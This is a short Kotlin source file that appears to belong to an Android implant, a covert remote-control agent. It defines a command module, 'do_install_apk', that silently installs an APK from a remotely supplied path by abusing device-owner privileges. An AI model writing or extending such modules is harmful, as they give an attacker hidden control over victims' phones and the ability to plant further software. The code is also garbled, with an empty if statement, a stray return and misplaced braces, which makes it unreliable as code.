package com.platform.agent.modules

import android.content.Context
import com.platform.agent.oem.DeviceOwnerHelper
import org.json.JSONObject

object DeviceOwnerInstallModule : ImplantModule {
    override val commandName = "do_install_apk"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val path = params.optString("path", "").trim()
            if (path.isEmpty())
            val result = JSONObject().put("ok", false).put("error", "missing_path")
        return DeviceOwnerHelper.silentInstallApk(context, path)
    }
            if (result is JSONObject && !result.has("ok")) result.put("ok", true)
            result
        } catch (e: Exception) {
            JSONObject().put("ok", false).put("error", e.message ?: "do_install_apk_failed")
        }
    }
